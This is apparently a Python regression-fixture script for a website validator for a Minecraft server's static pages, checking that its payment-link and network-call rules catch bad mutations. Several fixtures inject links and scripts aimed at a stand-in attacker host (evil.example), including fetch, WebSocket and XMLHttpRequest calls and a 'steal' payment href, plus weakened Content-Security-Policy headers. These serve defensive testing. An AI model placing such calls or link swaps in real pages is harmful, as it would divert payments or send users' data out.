#!/usr/bin/env python3
"""GEAEXSMP validator v4.3 fixture additions — CG-VT28..CG-VT38.
From ChatGPT MSG-2026-0005 (CG-R41-02 / CG-R41-03): the negative
regression fixtures for every demonstrated v4.1 mechanism miss,
plus the CSP-01 cases. Self-contained: builds the same compliant
baselines as run_fixtures.py (modernized with the CSP meta) and
runs the v4.3 validator (round4/validator/validate.py).
Prints one summary line per fixture and a TOTAL line.
"""
import os, shutil, subprocess, sys, tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
PROJ = os.path.dirname(os.path.dirname(HERE))
VALIDATOR = os.path.join(PROJ, "round4", "validator", "validate.py")

WORKFLOW = """name: Deploy static content to Pages
on:
  push:
    branches: ["main"]
  workflow_dispatch:
permissions:
  contents: read
  pages: write
  id-token: write
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262
        with:
          persist-credentials: false
      - name: Validate publication candidate
        run: python3 tools/validate.py .
      - uses: actions/configure-pages@983d7736d9b0ae728b81ab479565c72886d7745b
      - uses: actions/upload-pages-artifact@56afc609e74202658d3ffba0e8f6dda462b719fa
        with:
          path: public/
      - uses: actions/deploy-pages@368f82528645a54fb793d4d04e342629a3f51346
"""

CSP_META = ('<meta http-equiv="Content-Security-Policy" content="'
            "default-src 'self'; script-src 'self'; "
            "style-src 'self' https://fonts.googleapis.com; "
            "font-src 'self' https://fonts.gstatic.com; "
            "img-src 'self'; connect-src 'self'; form-action 'self'; "
            "base-uri 'self'; object-src 'none'\">")

BASE_INDEX = """<!DOCTYPE html>
<html lang="en">
<head><meta charset="utf-8">""" + CSP_META + """<title>Fixture</title></head>
<body>
<div class="preview-banner">DEVELOPMENT PREVIEW — PAYMENTS LIVE (MANUAL FULFILLMENT)</div>
<div class="server-status">SERVER STATUS NOT VERIFIED</div>
<h1>GEAEXSMP fixture page</h1>
</body>
</html>
"""

# v4.7 baseline modernization (decisions batch 2, Dec 20, 2026):
# the compliant flow panel also carries the D9 order-reference
# line, the D14 purchase-history sentence and the D7
# ticket-recognition line, because ORD-01 / HIS-01 / DSC-01
# (v4.7) require them in visible text. Mutations and expected
# outcomes are unchanged; only the compliant baseline moved with
# policy (same treatment as the v4 banner wording and the v4.3
# CSP meta).
# v4.8 baseline modernization (decisions batch 3): the shared
# flow panel also carries the official support email
# (CNT-01) and the unified homepage also carries the
# join-steps section naming the three owner-approved
# friend-bot gamertags (JOIN-01). Recorded in the v4.8
# validator header; no mutation or expectation changed.
FLOW_PANEL = """<div class="flow-panel">
<p><strong>Opening Cash App is not a payment.</strong> Fulfillment
is manual. <strong>No timeframe is promised.</strong> Support is
through Discord tickets.</p>
<p>Your order reference: GX-XXXXXX — quote it in any
support ticket</p>
<p>Your purchase history is kept in a private register. To see
your own history, open a Discord ticket with your exact in-game
name and your payment's transaction ID or order reference.</p>
<p>Want a thank-you shout-out? Open a ticket in the GEAEXSMP
Discord after you pay and tell us your Discord username —
we'll thank you there.</p>
<a class="btn" href="https://cash.app/$iiGeaex" target="_blank"
   rel="noopener">Open Cash App</a>
<p>Purchase help: Discord tickets or support@geaexsmp.net.</p>
</div>
"""

JOIN_SECTION = """<!-- JOIN-STEPS:BEGIN -->
<div class="section">
<div class="section-title">How to join</div>
<p>Java Edition (PC): set the Server Address to
<code>play.geaexsmp.net:25566</code>.</p>
<p>Bedrock: enter play.geaexsmp.net as the address, and set
the port to 25567.</p>
<p>Console: add the friend bots GNCJoin, GNetworkConnect and
JoinGSN as Xbox friends, then join the bot's game.</p>
</div>
<!-- JOIN-STEPS:END -->
"""

def write(tree, rel, content, mode="w"):
    p = os.path.join(tree, rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, mode) as f:
        f.write(content)

def baseline(tree):
    write(tree, "README.md", "# Development preview\n")
    write(tree, ".github/workflows/pages.yml", WORKFLOW)
    write(tree, "public/index.html", BASE_INDEX)
    write(tree, "tools/validate.py", "# fixture copy of the validator\n")

def unified_baseline(tree):
    baseline(tree)
    links = "\n".join(
        f'<a href="{u}">link</a>' for u in [
            "https://facebook.com/groups/1826339348418647/",
            "https://facebook.com/profile.php?id=1428018050398989",
            "https://minecraftservers.org/vote/696685",
            "https://minecraft-server-list.com/server/525280/",
            "https://www.minerank.com/geaexsmp/vote",
            "https://rules.geaexsmp.net/",
            "https://geaexsmp.net/legal",
            "https://discord.gg/CfHrTwzwsQ",
            "https://shop.geaexsmp.net/",
            "https://map.geaexsmp.net/",
            "https://status.geaexsmp.net/",
        ])
    write(tree, "public/index.html", BASE_INDEX.replace(
        "</body>", links + "\n" + JOIN_SECTION + "</body>"))
    write(tree, "public/shop/index.html", BASE_INDEX.replace(
        "</body>", FLOW_PANEL + "</body>"))
    write(tree, "public/donate/index.html", BASE_INDEX.replace(
        "</body>",
        "<p>Donations help cover the costs of running GEAEXSMP.</p>\n"
        + FLOW_PANEL + "</body>"))
    write(tree, "public/app/index.html", BASE_INDEX.replace(
        "</body>", "<p>LinkShare was discontinued by the owner.</p></body>"))
    write(tree, "public/status.json", "{}\n")
    # v4.9 baseline modernization (RTE-01 amendment): the
    # compliant unified baseline also carries the /server/
    # route, mandatory on the unified tree since v4.9.
    # Recorded in the v4.9 validator header; no mutation or
    # expected outcome in this runner changed.
    write(tree, "public/server/index.html", BASE_INDEX.replace(
        "<h1>GEAEXSMP fixture page</h1>",
        "<h1>GEAEXSMP fixture server page</h1>"))

def run_validator(tree):
    r = subprocess.run([sys.executable, VALIDATOR, tree],
                       capture_output=True, text=True)
    fails = [ln.split()[1] for ln in r.stdout.splitlines()
             if ln.startswith("FAIL ")]
    tb = "Traceback" in (r.stdout + r.stderr)
    return r.returncode, fails, tb

results = []
def record(fid, expected_exit, tree):
    code, fails, tb = run_validator(tree)
    ok = (code == expected_exit) and not tb
    results.append(ok)
    print(f"{fid}: expected exit {expected_exit}, observed {code}, "
          f"FAILs {fails or '-'}"
          f"{', TRACEBACK!' if tb else ''} -> {'MATCH' if ok else 'DEVIATION'}")

def vt(fid, expected, mutate=None, unified=False):
    tree = tempfile.mkdtemp(prefix=fid + "-")
    (unified_baseline if unified else baseline)(tree)
    if mutate:
        mutate(tree)
    record(fid, expected, tree)
    shutil.rmtree(tree, ignore_errors=True)

def add_to_index(snippet):
    return lambda t: write(t, "public/index.html",
        BASE_INDEX.replace("</body>", snippet + "</body>"))

# ---- CG-R41-03: PAY-01 extraction (HTML parser) ----
# Unquoted external href: the v4.1 regex missed this entirely.
vt("CG-VT28", 1, add_to_index(
    '<a href=https://evil.example/pay>pay</a>'))
# data-href decoy (external), real href benign: the parser must
# judge the REAL href -> compliant. (The v4.1 regex captured the
# data-href value as the href and failed this page — the exact
# CG-R41-03 miss.)
vt("CG-VT29", 0, add_to_index(
    '<a data-href="https://evil.example/decoy" '
    'href="https://geaexsmp.net/">site</a>'))
# data-href carrying a WRONG cash.app handle, real href approved:
# extraction approves the real href, but PAY-01's separate
# bare-token layer still fails any wrong-handle cash.app reference
# anywhere in a published file -> exit 1 by design.
vt("CG-VT29B", 1, add_to_index(
    '<a data-href="https://cash.app/$NotTheOwner" '
    'href="https://cash.app/$iiGeaex">pay</a>'))
# data-href decoy benign, real href evil: parser must catch the
# REAL href (the old first-capture behaviour judged the decoy).
vt("CG-VT30", 1, add_to_index(
    '<a data-href="https://geaexsmp.net/" '
    'href="https://evil.example/steal">pay</a>'))
# Uppercase tag/attribute with single-quoted value.
vt("CG-VT31", 1, add_to_index(
    "<A HREF='https://evil.example/x'>pay</A>"))
# Whitespace-padded attribute assignment.
vt("CG-VT32", 1, add_to_index(
    '<a href = "https://evil.example/x">pay</a>'))
# Unquoted APPROVED destination: parser sees it, policy approves
# it -> compliant (proves unquoted parsing is not a blanket ban).
vt("CG-VT33", 0, add_to_index(
    '<a href=https://cash.app/$iiGeaex>pay</a>'))

# ---- CG-R41-02: NET-01 call-site analysis ----
# Variable destination (ChatGPT's exact miss class).
vt("CG-VT34", 1, add_to_index(
    '<script>var u = "https://evil.example/x"; fetch(u);</script>'))
# Template-literal destination with interpolation.
vt("CG-VT35", 1, add_to_index(
    '<script>fetch(`https://evil.example/${name}`);</script>'))
# wss WebSocket destination (ChatGPT's exact miss class).
vt("CG-VT36", 1, add_to_index(
    '<script>new WebSocket("wss://evil.example/socket");</script>'))
# XHR with a variable destination.
vt("CG-VT37", 1, add_to_index(
    '<script>var x = new XMLHttpRequest(); x.open("GET", dest);</script>'))
# Control: same-origin literal fetch only -> compliant.
vt("CG-VT38", 0, add_to_index(
    '<script>fetch("status.json").then(function(r){ return r.json(); });</script>'))

# ---- CG-R41-02: CSP-01 ----
# Unified baseline with the CSP meta stripped from the shop page.
def strip_csp_shop(t):
    p = os.path.join(t, "public/shop/index.html")
    write(t, "public/shop/index.html",
          open(p).read().replace(CSP_META, ""))
vt("CG-VT39", 1, strip_csp_shop, unified=True)
# script-src weakened with 'unsafe-inline' -> FAIL.
vt("CG-VT40", 1, lambda t: write(t, "public/index.html",
    BASE_INDEX.replace("script-src 'self';",
                       "script-src 'self' 'unsafe-inline';")))
# connect-src opened to * -> FAIL.
vt("CG-VT41", 1, lambda t: write(t, "public/index.html",
    BASE_INDEX.replace("connect-src 'self';", "connect-src *;")))
# connect-src widened with an extra host -> FAIL (exact-set
# equality: an added source is a policy change).
vt("CG-VT42", 1, lambda t: write(t, "public/index.html",
    BASE_INDEX.replace("connect-src 'self';",
                       "connect-src 'self' https://evil.example;")))

matched = sum(results)
print(f"\nTOTAL: {matched}/{len(results)} matched expected outcomes")
sys.exit(0 if matched == len(results) else 1)
